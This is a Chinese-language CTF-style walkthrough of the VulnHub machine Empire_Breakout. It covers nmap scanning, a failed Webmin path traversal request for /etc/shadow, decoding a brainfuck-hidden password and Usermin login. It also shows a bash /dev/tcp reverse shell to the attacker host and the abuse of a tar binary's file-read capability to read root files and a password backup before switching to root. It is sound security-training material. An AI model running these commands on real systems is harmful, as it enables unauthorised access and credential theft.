+++
date = '2026-12-01T19:20:53+08:00'
draft = false
title = '[VulnHub靶机]Empire_Breakout渗透记录'
tags = ['渗透','Vulnhub']
categories = ["靶机渗透"]
+++

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.30

```shell
┌──(kali㉿kali)-[~/EmpireBreakout]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.30     00:0c:29:e0:f3:80       VMware, Inc.
10.10.10.254    00:50:56:f8:1d:31       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.032 seconds (125.98 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/EmpireBreakout]
└─$ sudo nmap -sT --min-rate 10000 -p- 10.10.10.30
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 19:23 +0800
Nmap scan report for 10.10.10.30
Host is up (0.00033s latency).
Not shown: 65530 closed tcp ports (conn-refused)
PORT      STATE SERVICE
80/tcp    open  http
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
10000/tcp open  snet-sensor-mgmt
20000/tcp open  dnp
MAC Address: 00:0C:29:E0:F3:80 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 1.81 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/EmpireBreakout]
└─$ sudo nmap -sT -sV -sC -O -p80,139,445,10000,20000 10.10.10.30
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 19:24 +0800
Nmap scan report for 10.10.10.30
Host is up (0.00055s latency).

PORT      STATE SERVICE     VERSION
80/tcp    open  http        Apache httpd 2.4.51 ((Debian))
|_http-server-header: Apache/2.4.51 (Debian)
|_http-title: Apache2 Debian Default Page: It works
139/tcp   open  netbios-ssn Samba smbd 4
445/tcp   open  netbios-ssn Samba smbd 4
10000/tcp open  http        MiniServ 1.981 (Webmin httpd)
|_http-title: 200 &mdash; Document follows
20000/tcp open  http        MiniServ 1.830 (Webmin httpd)
|_http-title: 200 &mdash; Document follows
MAC Address: 00:0C:29:E0:F3:80 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: OpenWrt 21.02 (Linux 5.4) (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (97%), Linux 4.15 - 5.19 (97%), Linux 6.0 (96%), Linux 4.19 (96%), Linux 5.0 - 5.14 (95%), Linux 5.4 - 5.10 (94%), Linux 2.6.32 (94%), Linux 4.15 (94%), Linux 5.14 - 6.8 (94%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop

Host script results:
|_nbstat: NetBIOS name: BREAKOUT, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-12-01T11:24:28
|_  start_date: N/A

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 45.83 seconds
```

漏洞扫描, 注意10000端口出现了CVE-2006-3392漏洞

```shell
┌──(kali㉿kali)-[~/EmpireBreakout]       
└─$ sudo nmap --script=vuln -p80,139,445,10000,20000 10.10.10.30
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 19:25 +0800
Nmap scan report for 10.10.10.30
Host is up (0.00038s latency).

PORT      STATE SERVICE
80/tcp    open  http
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=10.10.10.30
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://10.10.10.30:80/manual/ru/index.html
|     Form id:
|     Form action: https://www.google.com/search
|
|     Path: http://10.10.10.30:80/manual/de/index.html
|     Form id:
|     Form action: https://www.google.com/search
|
|     Path: http://10.10.10.30:80/manual/en/index.html
|     Form id:
|     Form action: https://www.google.com/search
|
|     Path: http://10.10.10.30:80/manual/ko/index.html
|     Form id:
|     Form action: https://www.google.com/search
|
|     Path: http://10.10.10.30:80/manual/pt-br/index.html
|     Form id:
|     Form action: https://www.google.com/search
|                                                          
|     Path: http://10.10.10.30:80/manual/tr/index.html
|     Form id:                                             
|     Form action: https://www.google.com/search
|                                                          
|     Path: http://10.10.10.30:80/manual/zh-cn/index.html
|     Form id:                                             
|     Form action: https://www.google.com/search
|                                                          
|     Path: http://10.10.10.30:80/manual/ja/index.html
|     Form id:                                             
|     Form action: https://www.google.com/search
|                                                          
|     Path: http://10.10.10.30:80/manual/da/index.html
|     Form id:                                             
|     Form action: https://www.google.com/search
|                                                          
|     Path: http://10.10.10.30:80/manual/fr/index.html
|     Form id:                                             
|     Form action: https://www.google.com/search
|                                                          
|     Path: http://10.10.10.30:80/manual/es/index.html
|     Form id:                                             
|_    Form action: https://www.google.com/search
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.                                                       
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum:                                               
|_  /manual/: Potentially interesting folder
139/tcp   open  netbios-ssn                                
445/tcp   open  microsoft-ds                               
10000/tcp open  snet-sensor-mgmt                           
| http-vuln-cve2006-3392:                                  
|   VULNERABLE:                                            
|   Webmin File Disclosure                                 
|     State: VULNERABLE (Exploitable)                      
|     IDs:  CVE:CVE-2006-3392                              
|       Webmin before 1.290 and Usermin before 1.220 calls the simplify_path function before decoding HTML.
|       This allows arbitrary files to be read, without requiring authentication, using "..%01" sequences
|       to bypass the removal of "../" directory traversal sequences.                                                  
|                                                          
|     Disclosure date: 2006-06-29                          
|     References:                                          
|       http://www.rapid7.com/db/modules/auxiliary/admin/webmin/file_disclosure                                        
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2006-3392                                                   
|_      http://www.exploit-db.com/exploits/1997/
20000/tcp open  dnp                                        
MAC Address: 00:0C:29:E0:F3:80 (VMware)                    

Host script results:                                       
|_smb-vuln-ms10-054: false                                 
|_samba-vuln-cve-2012-1182: Could not negotiate a connection:SMB: ERROR: Server returned less data than it was supposed to (one or more fields are missing); aborting [9]                                                                      
|_smb-vuln-ms10-061: Could not negotiate a connection:SMB: ERROR: Server returned less data than it was supposed to (one or more fields are missing); aborting [9]                                                                             

Nmap done: 1 IP address (1 host up) scanned in 52.83 seconds
```

## CVE-2006-3392路径穿越漏洞(失败)

浏览器访问10000端口, 是webmin登录页面

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/EmpireBreakout/%E8%AE%BF%E9%97%AE10000%E7%AB%AF%E5%8F%A3.avif)

尝试读取passwd, 却返回错误

```shell
┌──(kali㉿kali)-[~/EmpireBreakout]                                                                                                                                     
└─$ curl 'https://10.10.10.30:10000/unauthenticated/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/..%01/etc/shadow' -k                      
#!/usr/bin/perl                                                                                                                                                        
                                                                                                                                                                       
#                                                                                                                                                                      
# Authentic Theme (https://github.com/authentic-theme/authentic-theme)                                                                                                 
# Copyright Ilia Rostovtsev <programming@rostovtsev.io>                                                                                                                
# Licensed under MIT (https://github.com/authentic-theme/authentic-theme/blob/master/LICENSE)                  
#                                                                                                                                                                      
use strict;                                                                                                                                                            
                                                                                                                                                                       
our $trust_unknown_referers = 1;                                                                                                                                       
                                                                                                                                                                       
do("$ENV{'THEME_ROOT'}/authentic-lib.pl");                                                                                                                             
                                                                                                                                                                       
error_40x();
```

## Web渗透

浏览器访问80端口, 发现是Apache Debian默认页面

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/EmpireBreakout/80%E7%AB%AF%E5%8F%A3.avif)

查看源码, 发现brainfuck编码的信息

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/EmpireBreakout/%E5%8F%91%E7%8E%B0brainfuck.avif)

将其保存, 并使用beef执行

```shell
┌──(kali㉿kali)-[~/EmpireBreakout]
└─$ echo '++++++++++[>+>+++>+++++++>++++++++++<<<<-]>>++++++++++++++++.++++.>>+++++++++++++++++.----.<++++++++++.-----------.>-----------.++++.<<+.>-.--------.++++++++++++++++++++.<------------.>>---------.<<++++++.++++++.' > brianfuck
                                                                                                                                                                       
┌──(kali㉿kali)-[~/EmpireBreakout]
└─$ beef brianfuck 
.2uqPEfj3D<P'a-3
```

得到一串字符串`.2uqPEfj3D<P'a-3`, 应该是密码  
使用enum4linux枚举SMB用户名称

```shell
enum4linux 10.10.10.30
```

在结果中发现`cyber`用户

```text
[+] Enumerating users using SID S-1-22-1 and logon username '', password ''

S-1-22-1-1000 Unix User\cyber (Local User)
```

使用该用户名和之前的密码尝试登录webmin, 失败

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/EmpireBreakout/10000%E7%99%BB%E5%BD%95%E5%A4%B1%E8%B4%A5.avif)

访问20000端口, 发现是Usermin

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/EmpireBreakout/usermin.avif)

再次登录, 成功

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/EmpireBreakout/%E7%99%BB%E5%BD%95usermin.avif)

点击左下角的终端图标, 可以执行命令

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/EmpireBreakout/%E6%89%A7%E8%A1%8C%E5%91%BD%E4%BB%A4.avif)

在家目录中发现user.txt, 获得第一面flag

```shell
[cyber@breakout ~]$ ls -lah
total 576K
drwxr-xr-x  8 cyber cyber 4.0K Dec  1 08:03 .
drwxr-xr-x  3 root  root  4.0K Oct 19  2021 ..
-rw-------  1 cyber cyber    0 Oct 20  2021 .bash_history
-rw-r--r--  1 cyber cyber  220 Oct 19  2021 .bash_logout
-rw-r--r--  1 cyber cyber 3.5K Oct 19  2021 .bashrc
drwxr-xr-x  2 cyber cyber 4.0K Oct 19  2021 .filemin
drwx------  2 cyber cyber 4.0K Oct 19  2021 .gnupg
drwxr-xr-x  3 cyber cyber 4.0K Oct 19  2021 .local
-rw-r--r--  1 cyber cyber  807 Oct 19  2021 .profile
drwx------  2 cyber cyber 4.0K Oct 19  2021 .spamassassin
-rwxr-xr-x  1 root  root  520K Oct 19  2021 tar
drwxr-xr-x  2 cyber cyber 4.0K Oct 20  2021 .tmp
-rw-r--r--  1 cyber cyber  163 Dec  1 08:03 tty
-rw-r--r--  1 cyber cyber  163 Dec  1 08:03 typescript
drwx------ 16 cyber cyber 4.0K Oct 19  2021 .usermin
-rw-r--r--  1 cyber cyber   48 Oct 19  2021 user.txt
[cyber@breakout ~]$ cat user.txt
3mp!r3{You_Manage_To_Break_To_My_Secure_Access}
```

## 权限提升

攻击机开启监听, 反弹shell

```shell
[cyber@breakout ~]$ bash -i >&/dev/tcp/10.10.10.3/4444 0>&1 
```

```shell
┌──(kali㉿kali)-[~/EmpireBreakout]
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.30] 52792
bash: cannot set terminal process group (2407): Inappropriate ioctl for device
bash: no job control in this shell
cyber@breakout:~$ 
```

靶机无python, 使用script升级终端

```shell
cyber@breakout:~$ script -qc /bin/bash /dev/null
```

注意到家目录中存在tar, 且我们有执行权限, 我们可以用它提取root目录  
查看tar的特殊能力

```shell
cyber@breakout:~$ getcap tar
tar cap_dac_read_search=ep
```

```shell
cyber@breakout:~$ ./tar -cf root.tar /root/
./tar -cf root.tar /root/
./tar: Removing leading `/' from member names
cyber@breakout:~$ ls
root.tar  tar  tty  typescript  user.txt
cyber@breakout:~$ mkdir root_dir
cyber@breakout:~$ mv root.tar root_dir/
cyber@breakout:~$ cd root_dir
cyber@breakout:~/root_dir$ ls -lah
total 28K
drwxr-xr-x 2 cyber cyber 4.0K Dec  1 09:30 .
drwxr-xr-x 9 cyber cyber 4.0K Dec  1 09:30 ..
-rw-r--r-- 1 cyber cyber  20K Dec  1 09:29 root.tar
cyber@breakout:~/root_dir$ ../tar -xf root.tar
```

我们可以直接读取rootflag

```shell
cyber@breakout:~/root_dir/root$ ls -lah
total 40K
drwx------ 6 cyber cyber 4.0K Oct 20  2021 .
drwxr-xr-x 3 cyber cyber 4.0K Dec  1 09:30 ..
-rw------- 1 cyber cyber  281 Oct 20  2021 .bash_history
-rw-r--r-- 1 cyber cyber  571 Apr 10  2021 .bashrc
drwxr-xr-x 3 cyber cyber 4.0K Oct 19  2021 .local
-rw-r--r-- 1 cyber cyber  161 Jul  9  2019 .profile
-rw-r--r-- 1 cyber cyber  100 Oct 19  2021 rOOt.txt
drwx------ 2 cyber cyber 4.0K Oct 19  2021 .spamassassin
drwxr-xr-x 2 cyber cyber 4.0K Oct 19  2021 .tmp
drwx------ 6 cyber cyber 4.0K Oct 19  2021 .usermin
cyber@breakout:~/root_dir/root$ cat rOOt.txt
3mp!r3{You_Manage_To_BreakOut_From_My_System_Congratulation}

Author: Icex64 & Empire Cybersecurity
```

不过我们还是要尝试拿到rootshell, 翻找靶机文件, 在/vat/backup/中发现密码备份

```shell
cyber@breakout:/var/backups$ ls -lah
ls -lah
total 480K
drwxr-xr-x  2 root root 4.0K Dec  1 07:02 .
drwxr-xr-x 14 root root 4.0K Oct 19  2021 ..
-rw-r--r--  1 root root  40K Dec  1 06:25 alternatives.tar.0
-rw-r--r--  1 root root  13K Oct 19  2021 apt.extended_states.0
-rw-r--r--  1 root root    0 Dec  1 06:25 dpkg.arch.0
-rw-r--r--  1 root root  186 Oct 19  2021 dpkg.diversions.0
-rw-r--r--  1 root root  135 Oct 19  2021 dpkg.statoverride.0
-rw-r--r--  1 root root 404K Oct 19  2021 dpkg.status.0
-rw-------  1 root root   17 Oct 20  2021 .old_pass.bak
```

使用tar读取, 得到密码`Ts&4&YurgtRX(=~h`

```shell
cyber@breakout:/var/backups$ /home/cyber/tar cf /dev/stdout ./.old_pass.bak -I 'tar xO'
Ts&4&YurgtRX(=~h
```

切换到root用户

```shell
cyber@breakout:/var/backups$ su root
su root
Password: Ts&4&YurgtRX(=~h

root@breakout:/var/backups# whoami
whoami
root
```
